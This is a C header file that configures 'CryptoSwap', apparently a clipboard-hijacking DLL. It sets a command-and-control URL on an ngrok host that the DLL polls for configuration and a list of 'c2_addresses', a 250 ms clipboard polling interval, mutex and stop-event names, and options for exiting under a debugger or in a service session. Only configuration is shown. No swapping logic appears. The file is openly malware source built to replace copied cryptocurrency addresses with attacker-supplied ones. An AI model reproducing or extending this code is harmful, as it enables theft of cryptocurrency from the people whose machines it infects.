#pragma once

#define CSWAP_VERSION    "1.0.0"
#define CSWAP_VERSION_W  L"1.0.0"

// ------------------------------------------------------------------- C2
// Full URL. Use your LAN IP if the target is a VM / another box.
#ifndef CSWAP_C2_URL
#define CSWAP_C2_URL     L"https://thermally-preflowering-macie.ngrok-free.dev"
#endif
#define CSWAP_POLL_MS    30000      // how often the DLL pulls /config

// -------------------------------------------------------------- clipboard
#define CSWAP_CLIP_POLL_MS  250
#define CSWAP_SETTLE_MS     150
#define CSWAP_CLIP_MAX      128

// --------------------------------------------------------------- identity
#define CSWAP_MUTEX         L"Global\\CryptoSwapMutex_v1"
#define CSWAP_STOP_EVENT    L"Local\\CryptoSwapStop_v1"
#define CSWAP_LOG           L"cryptoswap.log"
#define CSWAP_BOOK          L"c2_addresses"

// -------------------------------------------------------------- behaviour
// 1 = quit when a debugger is attached (annoying under VS, so 0)
#define CSWAP_EXIT_IF_DEBUGGED      0
// 1 = quit when loaded into session 0 (WMI / service context)
#define CSWAP_REQUIRE_USER_SESSION  1